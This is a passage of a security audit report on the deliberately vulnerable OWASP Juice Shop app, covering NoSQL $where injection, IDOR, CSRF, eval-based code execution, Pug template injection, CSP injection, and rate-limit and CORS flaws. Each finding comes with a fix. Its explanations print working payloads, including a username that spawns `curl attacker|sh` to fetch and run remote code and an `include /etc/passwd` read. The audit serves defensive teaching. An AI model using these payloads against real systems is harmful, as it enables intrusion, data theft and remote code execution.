  - Blind boolean/time-based extraction: `0||sleep(2000)` or comparisons against other documents let an attacker read arbitrary data (e.g. user emails/password hashes from other collections) character by character from response timing/content, with no authentication required.
  - The "protection" that caps sleeps at 2000 ms (`global.sleep`, lines 17-26) is bypassable because the attacker does not have to use `sleep()` — an injected inline busy-loop (`0||!function(){while(1){}}()`-style payloads fit inside 40 chars when shortened, or via repeated cheap concurrent requests) exhausts CPU on the single-threaded DB/Node process, producing an unbounded denial of service.
  - On MongoDB deployments where legacy JS evaluation features are available (`eval`, `mapReduce`, `function()` bodies), the same primitive is a well-known stepping stone to remote code execution on the database host, which is why the original comment mentions RCE — truncation does not remove that risk, it only limits payload size.

  Impact: unauthenticated data exfiltration from any collection, query-logic bypass, and CPU-exhaustion DoS (potentially full RCE on the database tier). The fix is to never use `$where` with string input: use a parameterized query such as `find({ product: req.params.id })` (with validation/coercion), or at minimum reject any input failing a strict allow-list (e.g. `/^[A-Za-z0-9_-]+$/`) instead of truncating.

## routes/trackOrder.ts

### [HIGH] Server-side JavaScript / NoSQL injection in `$where` order lookup

- **File**: `routes/trackOrder.ts:18`
- **CWE**: CWE-943 (also CWE-89/CWE-94 class of query-language injection)
- **Evidence**:
```
      // Truncate id to avoid unintentional RCE
      const id = !utils.isChallengeEnabled(challenges.reflectedXssChallenge) ? String(req.params.id).replace(/[^\w-]+/g, '') : utils.trunc(req.params.id, 60)

      challengeUtils.solveIf(challenges.reflectedXssChallenge, () => { return id.includes('<iframe src="javascript:alert(`xss`)">') })
      db.ordersCollection.find({ $where: `this.orderId === '${id}'` }).then((order: any) => {
```
- **Explanation**: `req.params.id` is interpolated verbatim into the string passed to MongoDB's `$where` operator, which is evaluated as JavaScript server-side. The only sanitizing branch (`replace(/[^\w-]+/g, '')`) is skipped whenever the "reflected XSS" challenge is enabled (the default state of a fresh/unsolved Juice Shop instance); the alternate branch only truncates to 60 characters, which is more than enough for a payload such as:

  `GET /rest/track-order/'||this.email.match(/^a)||'` → evaluates as `this.orderId === ''||this.email.match(/^a)||''`,
  or `GET /rest/track-order/'||(sleep(5000))||'` for a time-based denial-of-service.

  Because the attacker controls arbitrary expressions inside the `$where` predicate, they can bypass the intended equality check entirely, perform blind boolean/time-based extraction of every field of every order/user document in the collection (PII, baskets, login credentials hashes, admin reviews), or stall the database with expensive/computational expressions. The "truncation to avoid unintentional RCE" comment is a false mitigation: it caps payload length but does not prevent script evaluation, and on MongoDB versions with the legacy JS engine (`$where` support, < 4.4/`mozjs` sandbox differences) the blast radius can extend further. The correct fix is to drop `$where` and use a parameterized equality filter, e.g. `db.ordersCollection.find({ orderId: id })`, or at minimum reject any `id` containing `'`, `"`, `\`, or backticks before use.

## routes/updateProductReviews.ts

### [CRITICAL] NoSQL Injection via unsanitized `req.body.id` in update filter
- **File**: `routes/updateProductReviews.ts:18`
- **CWE**: CWE-943
- **Evidence**:
```ts
    db.reviewsCollection.update( // vuln-code-snippet neutral-line forgedReviewChallenge
      { _id: req.body.id }, // vuln-code-snippet vuln-line noSqlReviewsChallenge forgedReviewChallenge
      { $set: { message: req.body.message } },
      { multi: true } // vuln-code-snippet vuln-line noSqlReviewsChallenge
    ).then(
```
- **Explanation**: `req.body.id` is attacker-controlled JSON and is inserted verbatim into the MongoDB query filter. By submitting a JSON object instead of a string (e.g. `{"id": {"$ne": null}, "message": "pwned"}` or `{"id": {"$regex": ""}}`), the attacker turns the lookup into an arbitrary match expression. Because the update is issued with `{ multi: true }`, the operator can rewrite *every* review document in the collection in a single request (the `noSqlReviewsChallenge` condition `result.modified > 1` explicitly rewards this). The same technique allows bypassing the ownership logic used for review forgery, since the filter is no longer constrained to a single `_id`.

### [HIGH] Missing authentication and authorization on review update (IDOR)
- **File**: `routes/updateProductReviews.ts:16`
- **CWE**: CWE-862
- **Evidence**:
```ts
    const user = security.authenticatedUsers.from(req) // vuln-code-snippet vuln-line forgedReviewChallenge
    db.reviewsCollection.update( // vuln-code-snippet neutral-line forgedReviewChallenge
      { _id: req.body.id }, // vuln-code-snippet vuln-line noSqlReviewsChallenge forgedReviewChallenge
      { $set: { message: req.body.message } },
```
- **Explanation**: The handler never rejects the request when `user` is falsy and never compares `original[0].author` with the authenticated user's email before performing the write — the ownership check exists only inside `challengeUtils.solveIf`, i.e. after the modification already happened. Any anonymous caller (no `x-access-token` header needed, `authenticatedUsers.from(req)` simply returns `null`) or any low-privileged user can POST `{"id": "<any review _id>", "message": "..."}` and overwrite other users' reviews, product ratings context and even deface all reviews. This is also a horizontal-privilege/IDOR flaw: the target document is chosen purely from a user-supplied key.

### [MEDIUM] Sensitive data and internal error disclosure in response bodies
- **File**: `routes/updateProductReviews.ts:25`
- **CWE**: CWE-209
- **Evidence**:
```ts
        (result: { modified: number, original: Array<{ author: any }> }) => {
          challengeUtils.solveIf(challenges.noSqlReviewsChallenge, () => { return result.modified > 1 }) // vuln-code-snippet hide-line
          challengeUtils.solveIf(challenges.forgedReviewChallenge, () => { return user?.data && result.original[0] && result.original[0].author !== user.data.email && result.modified === 1 }) // vuln-code-snippet hide-line
          res.json(result)
        }, (err: unknown) => {
          res.status(500).json(err)
        })
```
- **Explanation**: The raw driver result is echoed to the client. The `original` array contains the complete pre-update review documents (author identity/email, product id, internal `_id`), enabling enumeration of user data without any access control. On failure the whole driver `err` object is serialized, leaking connection/database internals, collection names and query fragments that make exploitation of the injection above materially easier.

_No vulnerabilities found._

## routes/updateUserProfile.ts

### [HIGH] Missing CSRF Protection on Profile Update (State-Changing Endpoint)
- **File**: `routes/updateUserProfile.ts:15-44`
- **CWE**: CWE-352
- **Evidence**:
```
export function updateUserProfile () {
  return async (req: Request, res: Response, next: NextFunction) => {
    const loggedInUser = security.authenticatedUsers.get(req.cookies.token)
...
        const savedUser = await user.update({ username: req.body.username })
```
- **Explanation**: The endpoint is authenticated purely by a cookie (`req.cookies.token`) and performs a state-changing write (`user.update`) with no anti-CSRF token, no custom-request-header requirement, and no `SameSite` restriction on the session cookie. An attacker can host a page containing an auto-submitting form (`<form action="/rest/user/update-profile" method="post"><input name="username" value="attacker"></form>`) or a `fetch(..., {credentials:'include'})` request; the browser attaches the victim's `token` cookie automatically and the server happily rewrites the victim's username (and re-issues/rotates their session token via `res.cookie('token', updatedToken)`). Impact: unauthenticated third party can permanently modify an authenticated user's profile/account identity, and combined with the account-data exposure on `/profile`, account takeover/harassment. The code itself only "detects" such a request to solve a CTF challenge (`challenges.csrfChallenge`) instead of rejecting it, confirming the weakness is real and reachable.

### [MEDIUM] Session Cookie Issued Without HttpOnly / Secure / SameSite Attributes
- **File**: `routes/updateUserProfile.ts:40-42`
- **CWE**: CWE-1004
- **Evidence**:
```
        const updatedToken = security.authorize(userWithStatus)
        security.authenticatedUsers.put(updatedToken, userWithStatus)
        res.cookie('token', updatedToken)
```
- **Explanation**: The freshly minted authentication token is written to the client with `res.cookie()` and no options object, so the cookie is sent without `HttpOnly`, `Secure` and `SameSite` flags. Because `HttpOnly` is absent, any XSS in the application (or any script loaded on the origin) can read `document.cookie('token')` and exfiltrate a long-lived, fully authenticated session token — turning a script-injection bug into a complete account takeover. Because `SameSite` is absent, the cookie is sent on cross-site requests, which is precisely what makes the missing-CSRF-token issue above exploitable, and because `Secure` is absent the token can leak over plaintext HTTP (downgrade/MITM on any mixed-content or HTTP navigation).

## routes/userProfile.ts

### [CRITICAL] Server-Side Code Injection (RCE) via `eval()` of user-controlled username
- **File**: `routes/userProfile.ts:65`
- **CWE**: CWE-95
- **Evidence**:
```
      if (utils.isChallengeEnabled(challenges.usernameXssChallenge)) {
        if (username?.match(/#{(.*)}/) !== null) {
          req.app.locals.abused_ssti_bug = true
          const code = username?.substring(2, username.length - 1)
          try {
            if (!code) {
              throw new Error('Username is null')
            }
            username = eval(code) // eslint-disable-line no-eval
```
- **Explanation**: `username` is loaded directly from the database for the authenticated user (line 41/52). Any authenticated (or, via self-registration, unauthenticated) attacker can set their username to a string matching `#{<arbitrary JS>}`, e.g. `#{require('child_process').execSync('id').toString()}` or `#{require('child_process').spawn('/bin/sh',['-c','curl attacker|sh'])}`. The substring between the braces is passed verbatim to `eval()` **inside the Node.js server process**, giving full arbitrary code execution with the privileges of the app (read `.env`/`config`, steal JWT keys and the whole user database, pivot into the internal network). No sanitization or sandboxing is applied, and the `catch` only masks syntax errors. This is unambiguous remote code execution.

### [HIGH] Server-Side Template Injection via dynamic `pug.compile()` of attacker-influenced template
- **File**: `routes/userProfile.ts:90`
- **CWE**: CWE-1336
- **Evidence**:
```
        const pug = (await import('pug')).default
        const fn = pug.compile(template)
```
- **Explanation**: `template` is the on-disk Pug source into which the raw username is interpolated at line 73 (`template.replace(/_username_/g, username)`) *before* being compiled. `pug.compile()` executes Pug expressions (`#{}`, `!{}`, `include`, `each`, function calls) at compile time, so any Pug metacharacter surviving the `\`-escaping reaches the compiler. Notably the `eval()` on line 65 can be used to *emit* a fresh Pug expression (e.g. username `#{'#{globalThis.process.mainModule.require("child_process").execSync("id")}'}`) which then executes during compilation, and the escaping applied on lines 67/70 is defeated by Pug's `\` handling / by the eval path. Impact is arbitrary code execution and server-side file disclosure (e.g. `include /etc/passwd`), identical in severity to the `eval()` finding but a distinct injection sink.

### [MEDIUM] Content-Security-Policy header built from user-controlled `profileImage` (CSP injection → policy bypass / XSS)
- **File**: `routes/userProfile.ts:91`
- **CWE**: CWE-693
- **Evidence**:
```
        const CSP = `img-src 'self' ${user?.profileImage}; script-src 'self' 'unsafe-eval'`
```
- **Explanation**: The `profileImage` value supplied by the user is concatenated straight into the `Content-Security-Policy` response header without sanitizing CSP directive delimiters. An attacker who controls their profile image (e.g. `x; script-src 'unsafe-inline'` or `x; default-src * data: blob:`) terminates the `img-src` directive and injects their own directives. Because a repeated `script-src` directive is ignored by CSP 1.0/2.0 semantics (the first matching directive wins), injecting an earlier `script-src 'unsafe-inline'` neutralizes the intended `'self'` restriction and re-enables inline scripts, turning the rendered profile page into a fully exploitable DOM/reflected XSS vector (exfiltrating the session cookie/token, performing state-changing requests as the victim). Even a benign-looking `data:`/`*` source enables content smuggling from the page.

### [LOW] Unescaped interpolation of configuration/theme values into compiled template
- **File**: `routes/userProfile.ts:79-86`
- **CWE**: CWE-1336
- **Evidence**:
```
      template = template.replace(/_title_/g, entities.encode(config.get<string>('application.name')))
      template = template.replace(/_favicon_/g, favicon())
      template = template.replace(/_bgColor_/g, theme.bgColor)
```
- **Explanation**: These values are substituted into the Pug source *before* `pug.compile()` runs, so any `#{...}`, `!{...}` or newline in the configuration value is interpreted as Pug code rather than data. `application.name` is HTML-entity encoded (harmless here) and the theme values come from in-repo constants, but `application.favicon` / `application.logo` are only passed through `utils.extractFilename()`. An attacker who can influence the deployed configuration (e.g. via a config/environment injection, a malicious theme file, or a filename containing `#{...}` in an uploaded asset path) obtains Pug code execution at compile time. The correct pattern is to pass these as data to the compiled template function instead of string-substituting them into the template source.

## server.ts

## Vulnerability Report: `server.ts`

### [HIGH] Missing function-level access control on `PUT /api/Products/:id`
- **File**: `server.ts:400`
- **CWE**: CWE-862
- **Evidence**:
```
    /* Products: Only GET is allowed in order to view products */ // vuln-code-snippet neutral-line changeProductChallenge
    app.post('/api/Products', security.isAuthorized()) // vuln-code-snippet neutral-line changeProductChallenge
    // app.put('/api/Products/:id', security.isAuthorized()) // vuln-code-snippet vuln-line changeProductChallenge
    app.delete('/api/Products/:id', security.denyAll())
```
- **Explanation**: The authorization middleware for `PUT /api/Products/:id` is commented out, but the `finale.resource({ model: ProductModel, endpoints: ['/api/Products', '/api/Products/:id'] })` registered later (line 538) still exposes the update route. No `security.isAuthorized()`/`isAccounting()` middleware sits in front of it, and no later middleware matches `PUT /api/Products/:id` (only `DELETE` is denied). An unauthenticated attacker can therefore send `PUT /api/Products/<id>` with an arbitrary JSON body and overwrite price, name, description or image URL of any product, enabling shop tampering / payment-manipulation and defacement of all storefront content.

### [HIGH] Rate-limit bypass through client-controlled `X-Forwarded-For` combined with `trust proxy`
- **File**: `server.ts:376`
- **CWE**: CWE-290
- **Evidence**:
```
    app.enable('trust proxy')
    app.use('/rest/user/reset-password', rateLimit({
      windowMs: 5 * 60 * 1000,
      max: 100,
      keyGenerator ({ headers, ip }: { headers: any, ip: any }) { return headers['X-Forwarded-For'] ?? ip } // vuln-code-snippet vuln-line resetPasswordMortyChallenge
    }))
```
- **Explanation**: The rate limiter buckets requests by the raw, attacker-supplied `X-Forwarded-For` header (falling back to `req.ip`, which — because `app.enable('trust proxy')` is set unconditionally with no trusted-proxy list — is also derived from that same header). An attacker simply sends a different `X-Forwarded-For: <random>` value on every request (or iterates a range) to obtain a fresh counter each time, completely defeating the 100-requests/5-min limit on `/rest/user/reset-password` and enabling unlimited token/password-reset brute forcing. The same `trust proxy` setting means every other limiter in this file that uses the default key generator (`req.ip`) — notably the 2FA verify/setup/disable limits at lines 489, 496 and 503 — is likewise trivially bypassed, allowing unlimited TOTP guessing and account takeover.

### [MEDIUM] Hardcoded cookie signing secret
- **File**: `server.ts:319`
- **CWE**: CWE-798
- **Evidence**:
```
  app.use(cookieParser('kekse'))
```
- **Explanation**: The secret used to sign/verify cookie values is a hardcoded literal committed in source. Anyone with read access to the repository (or who guesses this trivially weak value) can forge signature-valid cookies for every deployment. Because signed cookie values are trusted downstream (e.g. `i18n` cookie handling, any route/feature consuming `req.signedCookies`), an attacker can craft malicious signed cookie payloads to manipulate server-side behaviour or bypass checks that rely on cookie integrity. Secrets must come from environment/configuration, never from source.

### [MEDIUM] Unauthenticated Prometheus `/metrics` endpoint
- **File**: `server.ts:714`
- **CWE**: CWE-306
- **Evidence**:
```
    /* Serve metrics before the Angular catch-all so the route is reachable in all environments */
    app.get('/metrics', utils.asyncHandler(metrics.serveMetrics()))
```
  and at module scope:
```
  app.get('/metrics', utils.asyncHandler(metrics.serveMetrics())) // vuln-code-snippet vuln-line exposedMetricsChallenge
```
- **Explanation**: The metrics endpoint is mounted without `security.isAuthorized()`/IP filtering, so anonymous clients can scrape the full Prometheus registry. This leaks internal application state (custom Gauges/Counters such as registration, login and upload counters, request-volume and startup timing data, per-task timings), which is useful reconnaissance for timing attacks, credential-stuffing volume validation and identifying admin/feature-flag driven behaviour. It should be restricted to an internal monitoring network or protected by authentication.

### [MEDIUM] Access logs exposed via unauthenticated directory listing and file download
- **File**: `server.ts:304`
- **CWE**: CWE-538
- **Evidence**:
```
    /* /logs directory browsing */ // vuln-code-snippet neutral-line accessLogDisclosureChallenge
    app.use('/support/logs', serveIndexMiddleware, serveIndex('logs', { icons: true, view: 'details' })) // vuln-code-snippet vuln-line accessLogDisclosureChallenge
    app.use('/support/logs', verify.accessControlChallenges()) // vuln-code-snippet hide-line
    app.use('/support/logs/:file', serveLogFiles()) // vuln-code-snippet vuln-line accessLogDisclosureChallenge
```
- **Explanation**: `serveIndex('logs', …)` is registered *before* the access-control middleware, and `serve-index` terminates the response for directory requests — so the `verify.accessControlChallenges()` guard never executes for the listing. Any anonymous visitor can browse `/support/logs/` and then fetch arbitrary rotated log files (`access.log.YYYY-MM-DD`, `audit.json`) through `/support/logs/:file`. Access logs routinely contain URLs with secrets/tokens, session identifiers, internal paths and other users' data, so this is a direct sensitive-information disclosure.

### [MEDIUM] FTP document repository exposed via directory listing
- **File**: `server.ts:292`
- **CWE**: CWE-548
- **Evidence**:
```
    app.use('/ftp', serveIndexMiddleware, serveIndex('ftp', { icons: true })) // vuln-code-snippet vuln-line directoryListingChallenge
    app.use('/ftp(?!/quarantine)/:file', servePublicFiles()) // vuln-code-snippet vuln-line directoryListingChallenge
```
- **Explanation**: The `ftp` folder is served with a full directory index (`serve-index`) plus a catch-all file downloader. Anonymous users can enumerate every document in the folder (contracts, acquisition/certificate PDFs, credential-like files placed there by the app) and download all of them without authentication. There is no access control on this mount path, so it constitutes exposure of confidential directory contents (CWE-548 / CWE-200).

### [LOW] Wildcard-permissive CORS policy for all origins and methods
- **File**: `server.ts:184`
- **CWE**: CWE-942
- **Evidence**:
```
  /* Bludgeon solution for possible CORS problems: Allow everything! */
  app.options('*', cors())
  app.use(cors())
```
- **Explanation**: `cors()` is used with no options, so every response carries `Access-Control-Allow-Origin: *`, and `app.options('*')` pre-flights all methods/headers for every path. Any website the victim visits can therefore issue cross-origin requests and read all API responses from this host, and any newly added credentialed/JSON endpoint becomes reachable without an origin allowlist. An explicit origin allowlist should be configured instead of a blanket policy.

### [LOW] `errorhandler()` enabled unconditionally, leaking stack traces
- **File**: `server.ts:720`
- **CWE**: CWE-209
- **Evidence**:
```
    /* Error Handling */
    app.use(verify.errorHandlingChallenge())
    app.use(errorhandler())
```
- **Explanation**: The `errorhandler` middleware is installed without any environment gate. It renders full stack traces, internal file paths and framework details whenever `NODE_ENV` is not explicitly `production` (the default when unset), so unhandled errors (including those triggered deliberately by malformed input to the many custom parsers in this file) disclose internal implementation details that aid further exploitation. Stack-trace output should be limited to development and replaced by a generic error page otherwise.
